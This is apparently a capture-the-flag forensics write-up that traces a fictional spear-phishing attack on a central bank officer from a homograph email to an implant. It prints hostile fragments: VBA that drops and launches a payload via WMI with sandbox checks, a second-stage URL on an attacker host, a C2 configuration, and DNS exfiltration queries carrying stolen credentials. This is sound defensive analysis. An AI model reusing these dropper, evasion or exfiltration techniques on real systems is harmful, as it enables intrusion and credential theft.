# Operation Blackout

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | forensics |
| Challenges | 12, from Venom (50 points, 179 solves) to Deadlock (200 points, 112 solves) |
| Flags | `HLB2026{...}` |

A mission in twelve questions on the same three files. A spear-phishing email, pretending to come from the supplier VARELCORP, reached `j.aterbe@bct.gov.trv`, a settlement officer at the Central Bank of Tervalis (BCT). We get:

| File | Content |
|---|---|
| `courriel.eml` | the email, with the attachment `facture.docm` |
| `zone-dns.txt` | an offline extract of the DNS zones involved |
| `capture.pcap` | 20,138 packets from the victim's workstation, 4 August 2026, 18:37 to 20:15 (+0100) |

The questions follow the attack from the email to the implant. The IP addresses below come from the challenge and are all in documentation ranges (`192.0.2.0/24`, `203.0.113.0/24`).

| Question | Challenge | Section |
|---|---|---|
| 1. sender's domain | Venom | [The email](#1-the-email) |
| 2. IP of the sending server | Rat Line | [The email](#1-the-email) |
| 3. anti-forensics technique | Smoke Screen | [The macro](#2-the-macro-says-one-thing-and-runs-another) |
| 4. payload decryption key | Crowbar | [The key](#3-a-key-made-of-document-properties) |
| 5. dropped file | Ground Zero | [The payload](#4-the-hidden-executable) |
| 6. SHA-256 of the hidden executable | Crosshairs | [The payload](#4-the-hidden-executable) |
| 7. URL of the second stage | Arsenal | [Stage 1](#5-stage-1-fetching-the-second-stage) |
| 8. exfiltration domain | Hemorrhage | [Exfiltration](#8-exfiltration-over-dns) |
| 9. command server | Puppet Master | [Configuration](#7-the-configuration) |
| 10. stolen token | Collateral | [Exfiltration](#8-exfiltration-over-dns) |
| 11. impersonated process | Skinwalker | [Stage 2](#6-stage-2-a-fake-runtimebroker) |
| 12. mutex | Deadlock | [Stage 1](#5-stage-1-fetching-the-second-stage) |

## 1. The email

The `From` header shows `mateus.varga@varelcorp.var`, the real supplier. The headers that are harder to fake say otherwise. The DKIM signature names the domain that actually signed the message:

```text
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/simple; d=xn--varelcrp-s4a.var;
        s=sel1; t=1785833232; h=From:To:Subject:Date;
```

`xn--` marks a **punycode** domain, the ASCII form of a name with non-ASCII characters. Decoding it:

```bash
python3 -c "import codecs; print(codecs.decode('varelcrp-s4a','punycode'))"
# varelcörp
```

`varelcörp.var`, with `ö` instead of `o`: a **homograph** of the real domain. That's the answer to Venom.

The DNS extract explains why the email got through:

| Record | Value |
|---|---|
| `varelcorp.var TXT` | `v=spf1 ip4:192.0.2.200 -all` |
| `_dmarc.varelcorp.var TXT` | `v=DMARC1; p=none; rua=mailto:dmarc@varelcorp.var` |
| `xn--varelcrp-s4a.var TXT` | `v=spf1 include:_spf.kalnet.kal -all` |
| `sel1._domainkey.xn--varelcrp-s4a.var TXT` | the DKIM key for the selector used |

The message went through `relay-mail.kalnet.kal`. The real domain's SPF doesn't allow that server, but the homograph's SPF does, and its DKIM signature is valid. The real domain's DMARC policy is `p=none`, which never asks for rejection anyway.

For Rat Line, the `Received` headers are read **from the bottom up**: each server adds its line on top. The lowest external one is where the email entered the bank:

```text
from relay-mail.kalnet.kal (203.0.113.10) ... by mx.bct.gov.trv ... ESMTPS
```

The sending server is `203.0.113.10`. The body also quotes a real conversation (`In-Reply-To` and `References` on an existing thread, with a reply signed by the victim on 3 August), which makes the lure credible.

## 2. The macro says one thing and runs another

`olevba` shows the macro's source code, split into three modules (`AutoOpen`, `UpdateHeaders`, `UpdateFooters`). It only formats the document. Nothing malicious.

But a VBA project stores two things: the **source code**, and the **p-code**, the compiled form that Word actually runs when the version matches. `pcodedmp` disassembles the p-code:

```bash
olevba facture.docm
pcodedmp word/vbaProject.bin > pcode.txt
```

| | Source | P-code |
|---|---|---|
| declared functions | 4 | 9 |
| disk writes | none | `Open ... For Binary Access Write`, `Put` |
| COM calls | none | `GetObject` |

Five functions exist only in the p-code. Someone replaced the source with harmless code and left the malicious p-code in place. That's **VBA stomping**, the answer to Smoke Screen. The source is still there (just replaced), so it's stomping, not purging.

The p-code hides its strings with a XOR loop, `Chr(byte Xor k)`, with one key per module (`0x25`, `0x35`, `0x13`). We rebuilt them by taking the byte arrays from the disassembly and trying the three keys:

```python
import re
buf = []
for ln in open('pcode.txt').read().split('\n'):
    m = re.match(r'LitDI2 0x([0-9A-Fa-f]{4})$', ln.strip())
    if m:
        buf.append(int(m.group(1), 16)); continue
    m = re.match(r'ArgsLd (\S+) 0x([0-9A-Fa-f]{4})$', ln.strip())
    if m and buf and int(m.group(2), 16) == len(buf):
        for k in (0x25, 0x35, 0x13):
            t = ''.join(chr(c ^ k) for c in buf)
            if all(32 <= ord(c) < 127 for c in t):
                print(m.group(1), k, t)
    buf = []
```

- `LitDI2` pushes a 2-byte integer literal: the bytes of the array.
- `ArgsLd name N` calls the decoder with `N` arguments. When `N` matches the number of bytes collected, we have a full string.
- A key is right when the whole result is printable.

Among the strings: `TEMP`, `tgsync_cache.bin`, `winmgmts:\\.\root\cimv2`, `Win32_Process`, a `Run\SyncSvc` registry key, and WMI queries for the number of processors and the memory size. Two strings, `AES-256-CBC-PROD-K7X9M2` and `0x4F7A2B8C1D3E5F60`, look like a key but are decoys: there's no AES code anywhere in the project.

The macro also checks it isn't in a sandbox. It quits silently if the machine has fewer than 2 processors, less than 2 GB of RAM, or a computer name containing `SANDBOX`, `MALWARE` or `VIRUS`:

```vba
If oR.NumberOfLogicalProcessors < 2 Then Exit Sub
If CDbl(oR.TotalPhysicalMemory) < 2147483648# Then Exit Sub
```

## 3. A key made of document properties

The decryption key never appears in clear. The p-code builds it from three of the document's own properties:

```vba
k = Mid(Company, 8, 2) & Chr(45) & Mid(Category, 9, 4) & Chr(45) & Mid(RefCode, 5, 4)
arr(i) = arr(i) Xor Asc(Mid$(k, (i Mod Len(k)) + 1, 1))
```

| Property | File in the `.docm` | Value | Extract | Result |
|---|---|---|---|---|
| `Company` | `docProps/app.xml` | `Groupe VX Finances` | `Mid(8, 2)` | `VX` |
| `Category` | `docProps/core.xml` | `Facture 2026-T3` | `Mid(9, 4)` | `2026` |
| `RefCode` | `docProps/custom.xml` | `DOC-0007-INT` | `Mid(5, 4)` | `0007` |

`Chr(45)` is `-`, so the key is `VX-2026-0007` (Crowbar). Later we found the same string hard-coded in the second stage, which confirmed it.

## 4. The hidden executable

The payload is split in two custom XML parts of the document, each holding 12,972 characters of base64. They are concatenated in that order, decoded, then XORed with the key:

```python
import base64, re, hashlib
key = b'VX-2026-0007'
raw = b''
for f in ['customXml/item1.xml', 'customXml/item2.xml']:
    b64 = re.search(r'>([A-Za-z0-9+/=\s]{100,})<', open(f).read()).group(1)
    raw += base64.b64decode(re.sub(r'\s', '', b64))
pe = bytes(c ^ key[i % 12] for i, c in enumerate(raw))
open('stage1_payload.bin', 'wb').write(pe)
print(len(pe), pe[:2], hashlib.sha256(pe).hexdigest())
# 19456 b'MZ' 53f976d7166c6ce1…
```

A trap here: decoding `item1.xml` alone also gives something starting with `MZ`, but only 9,729 bytes, with section offsets pointing past the end of the file. The XOR key runs continuously across both parts, so they must be joined **before** decryption. The full executable is 19,456 bytes, and its SHA-256 is the Crosshairs flag.

The macro writes it and starts it like this:

```vba
p = Environ$("TEMP") & Chr(92) & "tgsync_cache.bin"
Open p For Binary Access Write As #f
Put #f, , arr
Close #f
GetObject("winmgmts:\\.\root\cimv2").Get("Win32_Process").Create(p, Null, Null, pid)
```

The dropped file is `%TEMP%\tgsync_cache.bin` (Ground Zero). Starting it through WMI makes `WmiPrvSE.exe` its parent instead of `WINWORD.EXE`, which hides the link between Word and the new process.

## 5. Stage 1: fetching the second stage

Stage 1 is a small 64-bit Windows program (MinGW-w64, not signed). It first makes sure it runs only once:

```asm
lea   r8,[rip+0x25bc]     ; "Global\Msk_9F3C7A21"
call  [CreateMutexA]
call  [GetLastError]
cmp   eax,0xb7            ; ERROR_ALREADY_EXISTS
```

A **mutex** is a named system object. If it already exists, another copy is running, and the program stops. Its name, `Global\Msk_9F3C7A21`, is the Deadlock flag.

Two strings in `.data` are XORed with the same key `VX-2026-0007`:

```python
d = open('stage1_payload.bin', 'rb').read()
k = b'VX-2026-0007'
for off, n in ((0x2600, 0x20), (0x2620, 0x1d)):
    print(bytes(c ^ k[i % 12] for i, c in enumerate(d[off:off + n])))
# b'/upd/7F3A/stage2.bin0007VX-2026-'
# b'stage-01.xn--varelcrp-s4a.var'
```

The port comes from the `WinHttpConnect` call: `mov r8d,0x50`, port 80, with no HTTPS flag. The full URL is `http://stage-01.xn--varelcrp-s4a.var/upd/7F3A/stage2.bin` (Arsenal).

That path never appears in the capture as a URL, though. The program requests `/health`, and the real path travels base32-encoded in a custom header:

```python
import base64
print(base64.b32decode('F52XAZBPG5DDGQJPON2GCZ3FGIXGE2LO' + '===='))
# b'/upd/7F3A/stage2.bin'
```

In the pcap, at 18:44:15, the workstation sends `GET /health` with `X-Sync: F52XAZBPG5DDGQJPON2GCZ3FGIXGE2LO` to `203.0.113.40:80`, and receives 25,092 bytes: a 4-byte prefix `60 91 f8 b3`, then `MZ`. Stage 1 checks that first byte (`cmp BYTE PTR [rsi],0x60`) before using the answer.

## 6. Stage 2: a fake RuntimeBroker

We exported the HTTP objects from the capture and cut the prefix off:

```bash
tshark -r capture.pcap --export-objects http,httpobj -q
python3 -c "
d = open('httpobj/health','rb').read(); i = d.find(b'MZ')
open('stage2.bin','wb').write(d[i:])"
```

Its version resource claims to be Microsoft's:

| Field | Value |
|---|---|
| `CompanyName` | `Microsoft Corporation` |
| `FileDescription` | `Runtime Broker` |
| `OriginalFilename` | `RuntimeBroker.exe` |

It copies itself to `%LOCALAPPDATA%\Microsoft\Windows\RuntimeBroker.exe`. The real `RuntimeBroker.exe` lives in `C:\Windows\System32`, is signed by Microsoft, and doesn't import `DnsQuery_A` or `CryptUnprotectData`. This one does. The impersonated process is `RuntimeBroker.exe` (Skinwalker).

Its strings use three layers of XOR: one byte `0x42` for the key `VX-2026-0007` itself, that key for most strings (exfiltration templates, `Tervabank\portal.cred`, `/upd/7F3A/cfg.dat`), and one byte `0x5a` for the mutex names and a 7-byte string, `VARELID`.

## 7. The configuration

Stage 2 makes a second `GET /health` request, with `X-Sync: F52XAZBPG5DDGQJPMNTGOLTEMF2A`, which decodes to `/upd/7F3A/cfg.dat`. The answer is 228 bytes of noise.

The binary contains an RC4 implementation. The key length shows in the key schedule: `imul rdx,rdx,0x24924925` followed by `shr rdx,0x20` is how compilers compute a division by 7, here for `i mod 7`. A 7-byte key: `VARELID`, the string decoded with `0x5a`, which the program decrypts on the stack right before calling RC4.

```python
def rc4(key, data):
    S = list(range(256)); j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 255; S[i], S[j] = S[j], S[i]
    i = j = 0; out = bytearray()
    for c in data:
        i = (i + 1) & 255; j = (j + S[i]) & 255; S[i], S[j] = S[j], S[i]
        out.append(c ^ S[(S[i] + S[j]) & 255])
    return bytes(out)

print(rc4(b'VARELID', open('httpobj/health(1)', 'rb').read()).decode())
```

```json
{"banner": "VARELID", "sleep": 60, "jitter": 15,
 "mutex": "Global\\Msk_9F3C7A21",
 "c2": "203.0.113.66", "port": 8443,
 "c2_backup": "203.0.113.67",
 "exfil_domain": "dns-sync.xn--varelcrp-s4a.var",
 "campaign": "MSK-CAMPAIGN-7F3A"}
```

The command server is `203.0.113.66:8443` (Puppet Master). The capture agrees: 81 TLS sessions to that address from 18:44:20 to 20:14:42, every 60 to 75 seconds (`sleep` 60 plus up to 15 of `jitter`), each exactly 2,816 bytes. They connect to the bare IP, without SNI. The backup server `.67` is never contacted.

## 8. Exfiltration over DNS

Between the configuration and the first beacon, the workstation sent nine DNS `TXT` queries to its internal resolver, every 0.4 to 0.7 seconds, all answered `"ok"`:

```bash
tshark -r capture.pcap -T fields -e dns.qry.name 2>/dev/null | grep dns-sync | sort -u
```

```text
000.cyitnout7wi6wvc54a2ownrtr7srkl.dns-sync.xn--varelcrp-s4a.var
001.fgiokig2usixv56y6na4amlav726de.dns-sync.xn--varelcrp-s4a.var
...
008.ehfjvbpn.dns-sync.xn--varelcrp-s4a.var
```

The exfiltration domain is `dns-sync.xn--varelcrp-s4a.var` (Hemorrhage). The binary holds the pieces of that format: the template `%03d.%s.%s` (chunk number, data, domain) and the base32 alphabet `abcdefghijklmnopqrstuvwxyz234567`. Queries go through the Windows API `DnsQuery_A`, so they leave through the company's own resolver.

Joining the chunks, decoding base32 and decrypting with the same RC4 key:

```python
import base64
labels = ['cyitnout7wi6wvc54a2ownrtr7srkl', 'fgiokig2usixv56y6na4amlav726de',
          'ku7xtbjg5htumybhivdaxsziuvthaj', 'tfmqqveeuwtncisotwxz6fox6wml5t',
          'pd5d7fx5ztqnbqchzucxt22nfkdmwv', '6lxos7uwilugy3whix6jdpggju6ldy',
          'lsxezflupkfudfbw3g4ivwq2otbzyn', 'vhiqzown5zfpjqoew4ilubdve7wjvu',
          'ehfjvbpn']
s = ''.join(labels).upper()
data = base64.b32decode(s + '=' * ((8 - len(s) % 8) % 8))
print(len(data))          # 155
print(rc4(b'VARELID', data).decode())
```

```text
sid=c3f0456f
host=BCT-WKS-07
user=j.aterbe@bct.gov.trv
rtgs_token=TVS-RTGS-…
cred=portal.bct.gov.trv|j.aterbe|<password>
campaign=MSK-CAMPAIGN-7F3A
```

The stolen data is an access token to RTGS, the interbank real-time settlement system, plus the officer's portal credentials, read from `Tervabank\portal.cred` with Windows DPAPI (`CryptUnprotectData`). The token is the Collateral flag.

## The whole attack in five seconds

The timeline from the pcap shows how fast it went once the payload ran:

| Time (+0100) | Event |
|---|---|
| 18:44:15.446 | first connection to `203.0.113.40:80` |
| 18:44:15.453 | stage 2 downloaded (25,092 bytes) |
| 18:44:15.616 | configuration downloaded (228 bytes) |
| 18:44:15.630 to 18:44:19.977 | nine DNS queries, 155 bytes exfiltrated |
| 18:44:20.681 | first beacon to `203.0.113.66:8443` |

The email arrived at 08:47 UTC, so the attachment was opened about nine hours later.
